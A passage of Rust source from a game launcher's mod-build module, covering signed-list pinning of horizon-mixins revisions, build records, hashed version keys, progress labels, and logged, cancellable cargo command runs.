        .map(|(_, p)| p.to_owned())
        .unwrap_or_default())
}

/// The first mod of `bundles` that no newest revision of horizon-mixins can be found with: it pins
/// one the releases list doesn't have (`listed`), and another mod a different one. Mods that all pin
/// the same one build with that, as a mod alone does.
fn unlisted_mixins(bundles: &[Bundle], listed: impl Fn(&str) -> bool) -> Option<&Bundle> {
    let pin = |bundle: &Bundle| bundle.native().mixins.clone();
    let others: std::collections::BTreeSet<String> = bundles.iter().map(pin).collect();
    if others.len() < 2 {
        return None;
    }
    // Without any listed one, the mods of one revision stay.
    let known = others.iter().any(|pin| listed(pin));
    let stays = others.first().filter(|_| !known);
    bundles
        .iter()
        .find(|bundle| !listed(&pin(bundle)) && Some(&pin(bundle)) != stays)
}

/// The signed lists one native operation (a build, a route or update check, an internals sync)
/// reads from start to end: taken once at its start through the refreshing path. A failed read
/// is kept as it is: a build whose every piece is kept needs no list.
type Lists = Result<crate::dist::Snapshot, String>;

thread_local! {
    static LISTS: std::cell::RefCell<Option<std::rc::Rc<Lists>>> =
        const { std::cell::RefCell::new(None) };
}

/// Holds the [`Lists`] of the operation running on this thread until it is dropped. An operation
/// inside another reads the outer one's.
pub struct Operation(bool);

impl Operation {
    /// Refreshes the lists, unless an outer operation on this thread already holds them: an
    /// operation started under the build lease or turn reads, never fetches.
    pub fn start() -> Self {
        Self::starting(crate::backend::release_list)
    }

    fn starting(read: impl FnOnce() -> Lists) -> Self {
        match LISTS.with(|held| held.borrow().is_some()) {
            true => Self(false),
            false => Self::with(read()),
        }
    }

    fn with(lists: Lists) -> Self {
        Self(LISTS.with(|held| {
            let mut held = held.borrow_mut();
            let outer = held.is_none();
            if outer {
                *held = Some(std::rc::Rc::new(lists));
            }
            outer
        }))
    }
}

impl Drop for Operation {
    fn drop(&mut self) {
        if self.0 {
            LISTS.with(|held| *held.borrow_mut() = None);
        }
    }
}

/// This thread's operation's lists; outside one, the records as they are now.
fn lists() -> std::rc::Rc<Lists> {
    LISTS
        .with(|held| held.borrow().clone())
        .unwrap_or_else(|| std::rc::Rc::new(crate::dist::snapshot()))
}

/// `read` on [`lists`]'s snapshot, or why there is none.
fn listed<T>(read: impl FnOnce(&crate::dist::Snapshot) -> Result<T, String>) -> Result<T, String> {
    read(lists().as_ref().as_ref().map_err(String::clone)?)
}

/// When the source `key` (`horizon-mixins@<rev>`) was committed (ISO 8601, so it sorts), as the
/// current releases list pins it: a source no list pins is refused.
fn committed(key: &str) -> Result<String, String> {
    listed(|snapshot| Ok(pinned_object(snapshot, key)?.date.clone()))
}

/// The source `key` the releases list pins (`horizon@<commit>`, `horizon-mixins@<rev>`).
fn pinned_object<'a>(
    snapshot: &'a crate::dist::Snapshot,
    key: &str,
) -> Result<&'a horizon_release_sign::dist::Object, String> {
    snapshot.releases()?.objects.get(key).ok_or_else(|| {
        trf(
            "{key} is a source Horizon's releases list doesn't pin, so it isn't used until a \
             list does.",
            &[("key", key)],
        )
    })
}

/// How [`build`] starts its error when mods pin another Horizon revision.
pub const MISMATCH: &str = "Made for other Horizon versions: ";

/// Each pinned mod whose Horizon revision isn't `revision`, as `id → pin`, and the build's.
fn mismatch(mods: &[Bundle], revision: &str) -> Option<String> {
    let list: Vec<String> = mods
        .iter()
        .map(|b| (b, &b.native().horizon))
        .filter(|(_, r)| *r != revision)
        .map(|(b, r)| format!("{} → {}", b.manifest.id, &r[..r.len().min(7)]))
        .collect();
    (!list.is_empty()).then(|| {
        format!(
            "{}; the build uses {}",
            list.join(", "),
            &revision[..revision.len().min(7)]
        )
    })
}

fn build_revision(base: &str, built_on: Option<&About>) -> Result<String, String> {
    built_on.map_or_else(|| revision_of(base), |about| Ok(about.horizon.clone()))
}

/// The build id (the Horizon commit) `version` (an installed release or Nightly) was built from:
/// a developer install's checkout, else what the release's signed copy of its SDK's index names
/// ([`sdk_cache::build_of`]).
pub fn revision_of(version: &str) -> Result<String, String> {
    if crate::developer_install::is_developer(version) {
        return crate::developer_install::revision(version);
    }
    let base = sdk_cache::reader();
    sdk_cache::build_of(version, &base).map_err(|refusal| refusal.to_string())
}

/// What a native build was made from: its `native-mods.json`.
#[derive(Clone, Debug, PartialEq)]
pub struct About {
    /// The release or Nightly it started from.
    pub base: String,
    /// The Horizon commit it compiled.
    pub horizon: String,
    /// What it compiles: the game or the headless engine a server runs.
    pub target: Target,
    /// The mods turned on that it was built without, and why.
    pub left_out: Vec<LeftOut>,
    /// The mods in it made for an earlier build whose names this build's SDK gave them.
    pub renamed: Vec<String>,
}

/// What installed native build `version` was made from; None for any other version.
pub fn about(version: &str) -> Option<About> {
    checked_about(version).ok().flatten()
}

pub(crate) fn checked_about(version: &str) -> Result<Option<About>, String> {
    if !is_native(version) {
        return Ok(None);
    }
    about_in(&backend::version_dir(version)).map(Some).ok_or_else(|| trf(
        "Native build {version} has a missing or invalid native-mods.json record. Rebuild it from an installed Horizon version.",
        &[("version", version)],
    ))
}

/// The build record (`native-mods.json`) in version folder `dir`, if it parses.
pub(crate) fn about_in(dir: &Path) -> Option<About> {
    let json: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(dir.join("native-mods.json")).ok()?).ok()?;
    let field = |name: &str| json[name].as_str().map(str::to_owned);
    Some(About {
        base: field("base")?,
        horizon: field("horizon").filter(|r| is_revision(r))?,
        target: match field("target").as_deref() {
            Some("server") => Target::Server,
            Some("client") => Target::Client,
            _ => return None,
        },
        left_out: json["left_out"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(LeftOut::from_json)
            .collect(),
        renamed: json["mods"]
            .as_array()
            .into_iter()
            .flatten()
            .filter(|m| m["renamed"] == true)
            .filter_map(|m| m["id"].as_str().map(str::to_owned))
            .collect(),
    })
}

/// The newest installed release or Nightly in `installed` (newest first).
/// Installed native clients retain their base's prepared data even when not selected.
pub(crate) fn resource_dependent(tag: &str) -> Option<String> {
    backend::installed()
        .into_iter()
        .find(|version| about(version).is_some_and(|about| about.base == tag))
}

pub(crate) fn resource_dependents(tag: &str) -> bool {
    resource_dependent(tag).is_some()
}

pub(crate) fn newest_installed(installed: &[String]) -> Option<&String> {
    installed
        .iter()
        .find(|t| backend::is_game_tag(t) || t.starts_with("nightly-"))
}

/// The installed version a build for an instance that plays `current` starts from: `current`
/// itself, so a rebuild stays on the Horizon it plays (a native build's own revision, [`about`]).
/// With `update`, or when it plays nothing installed, the newest installed release or Nightly.
/// An imported build is no commit to build on: its game files' version is.
pub fn base_for(current: Option<&str>, installed: &[String], update: bool) -> Option<String> {
    let imported = current.and_then(crate::build_import::about).map(|a| a.base);
    match imported.as_deref().or(current) {
        Some(v) if !update && installed.iter().any(|t| t == v) => Some(v.to_owned()),
        _ => newest_installed(installed).cloned(),
    }
}

/// The newer Horizon a build with `update` would move native build `version` to: the newest
/// installed release or Nightly, when it is newer than the one the build started from.
pub fn update_for(version: &str, installed: &[String]) -> Option<String> {
    newer_than(&about(version)?.base, installed)
}

pub fn newer_than(base: &str, installed: &[String]) -> Option<String> {
    newest_installed(installed)
        .filter(|n| *n != base && backend::compare_versions(n, base).is_gt())
        .cloned()
}

/// Every file under `dir`, by its path relative to `dir` (with `/`), sorted. A symlink is refused:
/// horizon-mixins refuses them too.
fn files(dir: &Path) -> Result<Vec<(String, PathBuf)>, String> {
    fn walk(root: &Path, dir: &Path, out: &mut Vec<(String, PathBuf)>) -> Result<(), String> {
        for entry in fs::read_dir(dir).map_err(|e| e.to_string())? {
            let entry = entry.map_err(|e| e.to_string())?;
            let (path, kind) = (entry.path(), entry.file_type().map_err(|e| e.to_string())?);
            if kind.is_symlink() {
                return Err(format!(
                    "{} is a link: copy the file instead.",
                    path.display()
                ));
            }
            if kind.is_dir() {
                walk(root, &path, out)?;
            } else if kind.is_file() {
                out.push((
                    path.strip_prefix(root)
                        .map_err(|e| e.to_string())?
                        .to_string_lossy()
                        .replace('\\', "/"),
                    path,
                ));
            } else {
                return Err(format!("{}: unsupported file type", path.display()));
            }
        }
        Ok(())
    }
    let mut out = Vec::new();
    walk(dir, dir, &mut out)?;
    out.sort();
    Ok(out)
}

/// The installed version `bundles` built on Horizon `revision` with horizon-mixins `mixins`
/// become: `native-<7 digits of the revision>-<12 hex digits>`. The two targets' keys never mix:
/// a server build salts its hash, so it is another version than the client build of the same
/// mods.
pub fn version_for(
    revision: &str,
    mixins: &str,
    profile: Profile,
    target: Target,
    platform: Option<&str>,
    sdk_sha: Option<&str>,
    bundles: &[Bundle],
) -> Result<String, String> {
    version_by(
        RULES, revision, mixins, profile, target, platform, sdk_sha, false, bundles,
    )
}

/// [`version_for`] of a launcher that builds by `rules`.
#[expect(clippy::too_many_arguments, reason = "each is a part of the key")]
fn version_by(
    rules: u32,
    revision: &str,
    mixins: &str,
    profile: Profile,
    target: Target,
    platform: Option<&str>,
    sdk_sha: Option<&str>,
    external_source: bool,
    bundles: &[Bundle],
) -> Result<String, String> {
    let mut hash = Sha256::new();
    let (cargo_profile, configs) = profile.cargo();
    // The SDK index's SHA is in the key: a republished SDK for the same
    // revision (a surface/slice fix) must not reuse a build linked against
    // the old slices as up to date. Developer builds pass `None` and keep
    // their current key.
    let rules = rules.to_string();
    for part in [STAGING, &rules, mixins, cargo_profile]
        .into_iter()
        .chain(configs.iter().copied())
        .chain([rust_toolchain::VERSION, revision])
        .chain(platform)
        .chain(sdk_sha)
    {
        hash.update(part.as_bytes());
        hash.update([0]);
    }
    if target == Target::Server {
        hash.update(target.name().as_bytes());
        hash.update([0]);
    }
    if external_source {
        hash.update(b"external-folder\0");
    }
    // bundles() reads folders in path order, which with their manifests decides trait dispatch
    // order: hashed in that order, a different order is another build. The Cargo and mod manifests
    // contain the feature definitions and requests, so changing either also changes the build.
    for b in bundles {
        hash.update(b.manifest.id.as_bytes());
        hash.update([0]);
        for (name, bytes) in package::checked_files(b)? {
            hash.update(name.as_bytes());
            hash.update((bytes.len() as u64).to_le_bytes());
            hash.update(&bytes);
        }
    }
    let key: String = hash.finalize()[..6]
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    Ok(format!("{PREFIX}{}-{key}", &revision[..7]))
}

/// A digest of a mod's files (name, length, bytes, sorted by name), kept in `native-mods.json` so
/// the Mods page sees a mod edited or reinstalled without a version bump.
pub fn digest<'a>(files: impl Iterator<Item = (&'a str, &'a [u8])>) -> String {
    let mut hash = Sha256::new();
    for (name, bytes) in files {
        hash.update(name.as_bytes());
        hash.update((bytes.len() as u64).to_le_bytes());
        hash.update(bytes);
    }
    hash.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The selected flat files, without compatibility metadata, in the same order as
/// `native_status::enabled` hashes an archive. Compiler caches and the Mods page use this digest;
/// installed-build identity separately includes the uses table that decides inclusion.
fn source_digest(bundle: &Bundle) -> Option<String> {
    Some(package::source_digest(
        &package::checked_files(bundle).ok()?,
    ))
}

/// Where a build is.
#[derive(Clone, Debug, PartialEq)]
pub enum Step {
    Rust(f32),
    Tool,
    Source(String),
    Mixins,
    /// A previously patched source snapshot was reused.
    CachedMixins,
    /// Which case the build is, before anything runs.
    Plan(Plan, Profile),
    /// Crates done, the total once cargo says it, and the one just started.
    Compile {
        done: usize,
        total: Option<usize>,
        name: String,
        profile: Profile,
    },
    /// The mods' own crates checked against Horizon's `Cargo.lock`.
    Crates,
    /// The mod tools (the SDK's slices) of a build are fetched: bytes done of the whole.
    Tools {
        build: String,
        done: u64,
        total: u64,
    },
    /// The mod tools of a build were all kept from an earlier build: nothing is downloaded.
    ToolsKept {
        build: String,
    },
    /// Each mod is checked against the build: how many.
    Checking(usize),
    /// A world was backed up before the mods saved in it were switched off: where.
    BackedUp(String),
    /// The mods compile against the prebuilt game: cargo's units done and in all, once it says
    /// them.
    PrebuiltMods(Option<(usize, usize)>),
    /// One mod's own library starts compiling: which, and how far through the mods.
    Mod {
        id: String,
        done: usize,
        total: usize,
    },
    /// The mods didn't build together and no error says which one is why: some of them compile
    /// again, a few at a time, to find it.
    Finding,
    Install,
    /// Another program, usually an antivirus scanning the new files, holds a file of the build
    /// being installed: the install waits for it (#27069).
    Held,
    /// This launcher's last build still cleans up its old files: this one waits for it.
    Waiting,
    /// Another build, a cache cleanup or Settings → Storage holds the build cache: this build
    /// waits for it (#19294).
    Busy,
    /// This mod was left out of the build.
    LeftOut(LeftOut),
    /// Cargo's timing report path when `--timings` was requested, or `None` when no Cargo build ran.
    Timings(Option<PathBuf>),
    /// The build ended: seconds it took.
    Done {
        secs: u64,
        profile: Profile,
        plan: Plan,
    },
}

/// The three stages a build passes through, as the Mods page's pills show them.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Stage {
    /// Tools, source and the prebuilt game fetched and made ready.
    Prepare,
    /// The game and the mods compile.
    Compile,
    /// The build is put in place for the instance.
    Install,
}

impl Stage {
    pub const ALL: [Self; 3] = [Self::Prepare, Self::Compile, Self::Install];

    pub fn label(self) -> &'static str {
        match self {
            Self::Prepare => tr("Prepare"),
            Self::Compile => tr("Build"),
            Self::Install => tr("Install"),
        }
    }
}

/// How far a build is: its stage, and how much of the whole when that is known.
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct Progress {
    pub stage: Stage,
    /// 0 to 1 within the stage, when the step reports it.
    pub fraction: Option<f32>,
}

impl Step {
    pub fn progress(&self) -> Progress {
        let (stage, fraction) = match self {
            Self::Rust(done) => (Stage::Prepare, Some(*done)),
            // Told in the middle of the mods' compile: the bar must not go back to its start.
            Self::Tool | Self::Source(_) | Self::Mixins | Self::CachedMixins => {
                (Stage::Compile, None)
            }
            // How many tries it takes isn't known.
            Self::Finding => (Stage::Compile, None),
            Self::Plan(..)
            | Self::Crates
            | Self::LeftOut(_)
            | Self::Checking(_)
            | Self::BackedUp(_)
            | Self::Waiting
            | Self::Busy => (Stage::Prepare, None),
            Self::ToolsKept { .. } => (Stage::Prepare, Some(1.)),
            Self::Tools { done, total, .. } => (
                Stage::Prepare,
                (*total > 0).then_some(*done as f32 / *total as f32),
            ),
            Self::Compile { done, total, .. } => (
                Stage::Compile,
                total.filter(|t| *t > 0).map(|t| *done as f32 / t as f32),
            ),
            Self::PrebuiltMods(units) => (
                Stage::Compile,
                units
                    .filter(|(_, total)| *total > 0)
                    .map(|(done, total)| done as f32 / total as f32),
            ),
            Self::Timings(_) => (Stage::Compile, None),
            Self::Mod { done, total, .. } => (
                Stage::Compile,
                (*total > 0).then(|| done.saturating_sub(1) as f32 / *total as f32),
            ),
            Self::Install | Self::Held => (Stage::Install, None),
            Self::Done { .. } => (Stage::Install, Some(1.)),
        };
        Progress { stage, fraction }
    }

    pub fn label(&self) -> String {
        match self {
            Self::Rust(done) => trf(
                "Downloading Rust {version} (once): {done}%",
                &[
                    ("version", rust_toolchain::VERSION),
                    ("done", &format!("{:.0}", done * 100.0)),
                ],
            ),
            Self::Tool => tr("Building horizon-mixins (once)").into(),
            Self::Source(revision) => trf(
                "Downloading Horizon's source at {revision}",
                &[("revision", &revision[..7])],
            ),
            Self::Mixins => tr("Applying the mixins").into(),
            Self::Finding => tr("Finding the mod that stops the build").into(),
            Self::CachedMixins => tr("Reusing patched game source").into(),
            Self::Crates => tr("Checking native dependency pins and the game graph").into(),
            Self::Tools { build, done, total } => trf(
                "Getting the mod tools for {build}: {done} of {total} MB",
                &[
                    ("build", build),
                    ("done", &(done / 1_000_000).to_string()),
                    ("total", &total.div_ceil(1_000_000).max(1).to_string()),
                ],
            ),
            Self::ToolsKept { build } => trf(
                "Using the mod tools for {build} kept from an earlier build",
                &[("build", build)],
            ),
            Self::BackedUp(said) => said.clone(),
            Self::Checking(count) => match count {
                1 => tr("Checking 1 mod").into(),
                count => trf("Checking {count} mods", &[("count", &count.to_string())]),
            },
            Self::PrebuiltMods(_) => tr("Compiling the mods against the prebuilt game").into(),
            Self::Mod { id, done, total } => trf(
                "Compiling {mod} ({done} of {total})",
                &[
                    ("mod", id),
                    ("done", &done.to_string()),
                    ("total", &total.to_string()),
                ],
            ),
            Self::Plan(plan, profile) => format!("{} ({})", plan.label(), profile.name()),
            Self::Compile {
                done,
                total,
                name,
                profile,
            } => match total {
                Some(total) => trf(
                    "Compiling the game ({profile}): {done} of {total} crates, now {name}",
                    &[
                        ("profile", profile.name()),
                        ("done", &done.to_string()),
                        ("total", &total.to_string()),
                        ("name", name),
                    ],
                ),
                None => trf(
                    "Compiling the game ({profile}): {done} crates, now {name}",
                    &[
                        ("profile", profile.name()),
                        ("done", &done.to_string()),
                        ("name", name),
                    ],
                ),
            },
            Self::Install => tr("Installing the build").into(),
            Self::Held => tr(
                "Waiting for another program, such as an antivirus, to let go of the new build…",
            )
            .into(),
            Self::Waiting => tr("Cleaning up the last build…").into(),
            Self::Busy => tr("Waiting for another build or a cache cleanup to finish…").into(),
            Self::LeftOut(left) => left.label(),
            Self::Timings(Some(path)) => trf(
                "Cargo timings: {path}",
                &[("path", &path.display().to_string())],
            ),
            Self::Timings(None) => tr("Cargo timings: no Cargo build ran.").into(),
            Self::Done { secs, .. } => trf(
                "Your mods are built (took {secs} s).",
                &[("secs", &secs.to_string())],
            ),
        }
    }

    /// The step as the window's build card says it, in a player's words: the compiler and the
    /// mod tools by what they are, the toolchain's own steps as getting ready. The command line
    /// and the log keep [`Self::label`].
    pub fn shown(&self) -> String {
        match self {
            Self::Rust(_) => tr("Downloading the compiler").into(),
            Self::Tool => tr("Getting the mod tools ready").into(),
            // The last step when the build is already there.
            Self::Plan(Plan::UpToDate, _) => tr("Up to date (no build needed)").into(),
            Self::Source(_) | Self::Crates | Self::Plan(..) => tr("Getting ready to build").into(),
            Self::Mixins | Self::CachedMixins => tr("Preparing your mods").into(),
            Self::PrebuiltMods(_) => tr("Building mods").into(),
            Self::Tools { done, total, .. } => trf(
                "Downloading the mod tools: {done} of {total} MB",
                &[
                    ("done", &(done / 1_000_000).to_string()),
                    ("total", &total.div_ceil(1_000_000).max(1).to_string()),
                ],
            ),
            Self::ToolsKept { .. } => tr("Using the mod tools already downloaded").into(),
            Self::Compile { .. } => tr("Building the game with your mods").into(),
            Self::Mod { id, done, total } => trf(
                "Building {mod} ({done} of {total})",
                &[
                    ("mod", id),
                    ("done", &done.to_string()),
                    ("total", &total.to_string()),
                ],
            ),
            _ => self.label(),
        }
    }
}

fn write_verbose_line(line: &str) {
    let mut stderr = std::io::stderr().lock();
    let _ = writeln!(stderr, "{line}");
    let _ = stderr.flush();
}

fn write_verbose_block(block: &str) {
    let mut stderr = std::io::stderr().lock();
    let _ = stderr.write_all(block.as_bytes());
    if !block.ends_with('\n') {
        let _ = stderr.write_all(b"\n");
    }
    let _ = stderr.flush();
}

/// Runs `cmd`, its output appended to the build log; `line` sees each line of its standard error.
/// An error ends with its first `error` lines and the last lines: a failed build script's output
/// alone could push the line naming its crate out of the last ones.
fn run(cmd: Command, what: &str, line: impl FnMut(&str)) -> Result<(), String> {
    run_verbose(cmd, what, false, line)
}

/// [`run`] that optionally mirrors filtered standard-error lines live to stderr.
fn run_verbose(
    cmd: Command,
    what: &str,
    verbose: bool,
    line: impl FnMut(&str),
) -> Result<(), String> {
    run_checked_inner(
        cmd,
        what,
        line,
        move |kept| {
            if verbose {
                write_verbose_line(kept);
            }
        },
        None::<fn(pipe::Reader)>,
    )
    .map_err(|e| e.error)
}

/// A failed command, with diagnostic ownership for build isolation.
struct Ran {
    error: String,
}

fn run_checked_streaming(
    cmd: Command,
    what: &str,
    verbose: bool,
    line: impl FnMut(&str),
    on_stdout: impl FnOnce(pipe::Reader) + Send,
) -> Result<(), Ran> {
    run_checked_inner(
        cmd,
        what,
        line,
        move |kept| {
            if verbose {
                write_verbose_line(kept);
            }
        },
        Some(on_stdout),
    )
}

fn run_checked_inner(
    mut cmd: Command,
    what: &str,
    mut line: impl FnMut(&str),
    mut mirror: impl FnMut(&str),
    on_stdout: Option<impl FnOnce(pipe::Reader) + Send>,
) -> Result<(), Ran> {
    let ran = |error: String| Ran { error };
    let mut log = fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(log_path())
        .map_err(|e| ran(e.to_string()))?;
    if CANCEL.load(Ordering::Relaxed) {
        return Err(ran(CANCELLED.into()));
    }
    let _ = writeln!(log, "$ {cmd:?}");
    // The output is read for whose fault an error is: colour codes would hide that.
    cmd.env("CARGO_TERM_COLOR", "never");
    if on_stdout.is_some() {
        cmd.stdout(Stdio::piped());
    } else {
        cmd.stdout(log.try_clone().map_err(|e| ran(e.to_string()))?);
    }
    let started = std::time::Instant::now();
    cmd.stderr(Stdio::piped());
    let mut child = backend::prepare_job::ManagedChild::spawn_build(cmd)
        .map_err(|e| ran(app_control(format!("Could not start {what}: {e}"))))?;
    let stdout = on_stdout.map(|handle| {
        let pipe = child.child_mut().stdout.take().expect("piped");
        (handle, pipe::Reader::new(pipe))
    });
    std::thread::scope(|scope| {
        let stdout_reader = stdout.map(|(handle, pipe)| scope.spawn(move || handle(pipe)));
        let mut tail = std::collections::VecDeque::new();
        let mut errors = culprit::Errors::default();
        let mut blocked = false;
        let stderr = pipe::Reader::new(child.child_mut().stderr.take().expect("piped"));
        let read_result = diagnostics::for_each_lossy_line(stderr, |text| {
            if let Some(kept) = log_text(&text) {
                let _ = writeln!(log, "{kept}");
                mirror(&kept);
            }
            line(&text);
            blocked |= rust_toolchain::blocked_by_app_control(&text);
            // Cargo's bar is no part of an error message.
            if parse_cargo(&text)
                .iter()
                .any(|said| matches!(said, Cargo::Progress(..)))
            {
                return;
            }
            errors.line(&text);
            if tail.len() == 12 {
                tail.pop_front();
            }
            tail.push_back(text);
        });
        if let Some(reader) = stdout_reader {
            let _ = reader.join();
        }
        let status = loop {
            let finished = child.try_finish();
            // Stop can arrive while try_finish checks or reaps the child.
            if CANCEL.load(Ordering::Relaxed) {
                child.terminate_and_reap();
                let _ = writeln!(log, "Build cancelled.");
                return Err(ran(CANCELLED.into()));
            }
            if let Some(status) = finished.map_err(|e| ran(e.to_string()))? {
                break status;
            }
            std::thread::sleep(pipe::POLL);
        };
        let took = started.elapsed();
        if status.success() {
            read_result.map_err(|e| ran(e.to_string()))?;
            // Every command of a native build says how long it took, so the log accounts for
            // the whole build and not only the steps that time themselves. The command's stdout
            // went into this log and may not have ended its last line.
            let mut last = *b"\n";
            if let Ok(mut read) = fs::File::open(log_path()) {
                if read.seek(SeekFrom::End(-1)).is_ok() {
                    let _ = read.read_exact(&mut last);
                }
            }
            let _ = writeln!(
                log,
                "{}{}",
                if last[0] == b'\n' { "" } else { "\n" },
                trf(
                    "{step}: {ms} ms",
                    &[("step", what), ("ms", &took.as_millis().to_string())],
                )
            );
            return Ok(());
        }
        let tail: Vec<String> = tail.into();
        errors.finish();
        let error = diagnostics::with_file_times_hint(diagnostics::with_internals_hint(failure(
            what,
            &status.to_string(),
            &errors.kept,
            &tail,
        )));
        Err(Ran {
            error: match blocked {
                true => with_app_control(error),
                false => app_control(error),
            },
        })
    })
}

/// What a cancelled build fails with: the card shows no error for it.
pub const CANCELLED: &str = "Build cancelled";

/// Ends the build with [`CANCELLED`] when the player cancelled it: checked between stages and
/// before anything is installed or selected, so a cancel never ends as a finished build.
pub(crate) fn check_cancelled() -> Result<(), String> {
    if CANCEL.load(Ordering::Relaxed) {
        return Err(CANCELLED.into());
    }
    Ok(())
}

static CANCEL: AtomicBool = AtomicBool::new(false);

/// Clears an earlier build's Stop. A build's starter calls it before the build's Stop can be
/// pressed (the window, before it shows the card and spawns the worker), so a Stop pressed
/// before the worker runs still ends that build; [`build_then`] doesn't clear it.
pub fn arm_cancel() {
    CANCEL.store(false, Ordering::Relaxed);
}

/// Stops the build under way: its command is killed and the build ends with [`CANCELLED`].
pub fn cancel() {
    CANCEL.store(true, Ordering::Relaxed);
}

/// `error` led by what to do when Windows' Smart App Control refused one of the build's
/// programs (#5911): cargo's own lines only say a build script was "never executed".
fn app_control(error: String) -> String {
    match rust_toolchain::blocked_by_app_control(&error) {
        true => with_app_control(error),
        false => error,
    }
}

fn with_app_control(error: String) -> String {
    format!("{}\n\n{error}", rust_toolchain::smart_app_control())
}

/// [`run`]'s error: the `errors` lines not already among the last ones (`tail`), then those.
pub fn failure(what: &str, status: &str, errors: &[String], tail: &[String]) -> String {
    let end = diagnostic(&tail.join("\n")).unwrap_or_else(|| tail.join("\n"));
    let first: Vec<&str> = errors
        .iter()
        .filter(|e| !e.lines().all(|line| tail.iter().any(|t| t == line)))
        .map(String::as_str)
        .collect();
    let (shown, first) = if first.is_empty() {
        ("The end of its output", String::new())
    } else {
        (
            "Its first errors and the end of its output",
            format!("{}\n…\n", first.join("\n")),
        )
    };
    format!(
        "{what} failed ({status}). {shown}, the whole of it in {}:\n{first}{end}",
        log_path().display()
    )
}

/// The mod among `ids` whose own compile `error` reports ([`failure`] led by `prebuilt::compiling`),
/// when its code is at fault: not for a linker, a full disk or a process that was ended.
pub fn compile_failed_mod<'a>(error: &str, ids: &'a [String]) -> Option<&'a String> {
    if !culprit::code_only(error) {
        return None;
    }
    ids.iter().find(|id| {
        // The launcher's own line: the compiler never begins one with a mod's words.
        let own = format!("{} failed (", compiling_mod(id));
        error.lines().any(|line| line.starts_with(&own))
    })
}

/// The mod among `ids` whose build script, features or Cargo.toml sections stopped the build
/// `error` describes, and why: `error` holds that refusal word for word (the build log keeps it).
pub fn refused_mod<'a>(error: &str, ids: &'a [String]) -> Option<(&'a String, Refusal)> {
    ids.iter().find_map(|id| {
        Refusal::of_mod(id)
            // The whole line: one mod's id can end another's (`ore`, `fast-ore`).
            .find(|refusal| {
                let refusal = refusal.to_string();
                error.lines().any(|line| line.trim_end() == refusal)
            })
            .map(|refusal| (id, refusal))
    })
}

/// Extracts the mod id from a mixin manifest or mod file path (e.g. `.../mixins.incoming/<mod_id>/...`
/// or `.../mods.incoming/<mod_id>/...`).
fn mod_id_from_file(file: &str) -> Option<&str> {
    for prefix in ["mixins.incoming", "mods.incoming"] {
        if let Some(pos) = file.find(prefix) {
            let rest = &file[pos + prefix.len()..];
            let sub = rest.trim_start_matches(['/', '\\']);
            if let Some(end) = sub.find(['/', '\\']) {
                let id = &sub[..end];
                if !id.is_empty() {
                    return Some(id);
                }
            }
        }
    }
    None
}

/// A horizon-mixins diagnostic (`{"code", "message", "file"}`) in one line, led by the mod it
/// names (`mod_id`, its `injection_id`, or extracted from its `file` path for `E_MODULE_CONFLICT`),
/// so a player with several mods sees which one doesn't apply to the build's Horizon: their files'
/// paths are deep in the launcher's folder.
fn diagnostic(text: &str) -> Option<String> {
    let start = text.find('{')?;
    let value: serde_json::Value = serde_json::from_str(&text[start..]).ok()?;
    let mod_id = value["mod_id"]
        .as_str()
        .or_else(|| value["file"].as_str().and_then(mod_id_from_file));
    let culprit = match (mod_id, value["injection_id"].as_str()) {
        (Some(m), Some(i)) => format!("{m} ({i}): "),
        (Some(m), None) => format!("{m}: "),
        _ => String::new(),
    };
    let mut line = format!(
        "{culprit}{}: {}",
        value["code"].as_str()?,
        value["message"].as_str()?
    );
    if let Some(file) = value["file"].as_str() {
        line += &format!(" ({file})");
    }
    Some(line)
}

/// horizon-mixins at commit `rev`, built once with the launcher's cargo (`cargo install --locked`)
/// from the source the releases list pins; `progress` hears [`Step::Tool`] only when it is built.
fn tool(rust: &Toolchain, rev: &str, progress: &impl Fn(Step)) -> Result<PathBuf, String> {
    let dir = root().join("tools").join(&rev[..12]);
    let bin = dir
        .join("bin")
        .join(format!("horizon-mixins{}", std::env::consts::EXE_SUFFIX));
    let key = format!("horizon-mixins@{rev}");
    let pin = listed(|snapshot| Ok(pinned_object(snapshot, &key)?.sha256.clone()))?;
    if !bin.is_file() || !made_under(&dir, &pin) {
        progress(Step::Tool);
        let _ = fs::remove_file(dir.join(PIN));
        let partial = dir.join(".source");
        let top = unpack_object_until(
            &format!("horizon-mixins@{rev}"),
            &partial,
            256 << 20,
            &|| Ok(()),
        )?;
        let mut cmd = rust.command(&rust.cargo());
        rust_toolchain::low_priority(&mut cmd);
        rust.configure_cargo(&mut cmd);
        cmd.args(["install", "--locked", "--path"])
            .arg(top.join("crates/horizon-mixins-cli"))
            .arg("--root")
            .arg(&dir);
        let built = run(cmd, "Building horizon-mixins", |_| {});
        let _ = fs::remove_dir_all(&partial);
        built?;
        fs::write(dir.join(PIN), &pin).map_err(|e| e.to_string())?;
    }
    crate::storage::mark_used(&dir).map_err(cache_error)?;
    Ok(bin)
}

/// The current list's digest of the Horizon source at `revision`.
fn source_pin(revision: &str) -> Result<String, String> {
    listed(|snapshot| {
        Ok(pinned_object(snapshot, &format!("horizon@{revision}"))?
            .sha256
            .clone())
    })
}

/// The file in a cache folder naming the list's digest of what the folder was made from.
const PIN: &str = ".pin";

/// The pin recorded in a source folder unpacked from a developer install's own snapshot.
const DEVELOPER_PIN: &str = "developer-source";

/// Whether the cache folder `dir` was made from what the current list pins at `pin`: one made
/// before the lists, or under another pin, is made again, never reused.
fn made_under(dir: &Path, pin: &str) -> bool {
    fs::read_to_string(dir.join(PIN)).is_ok_and(|made| made == pin)
}

/// External mixins traverse ordinary module declarations, not generated OUT_DIR includes.
/// Prepare their input separately so neither the downloaded source nor a cached snapshot changes.
fn prepare_mixins_source(source: &Path, prepared: &Path) -> Result<(), String> {
    // sync removes old files, not their directories. A leftover area directory without its
    // marker would make module discovery refuse the next revision after an interrupted build.
    if prepared.exists() {
        fs::remove_dir_all(prepared).map_err(|e| format!("{}: {e}", prepared.display()))?;
    }
    let result = sync(source, prepared)
        .and_then(|()| horizon_platform::mod_build::api_gen::materialize_game_modules(prepared));
    if result.is_err() {
        let _ = fs::remove_dir_all(prepared);
    }
    result
}

/// `horizon-mixins apply`: the mods in `mods` applied to `source`, into `out`. It runs
/// `cargo metadata`, so it gets the launcher's toolchain like a build does: on a computer with no
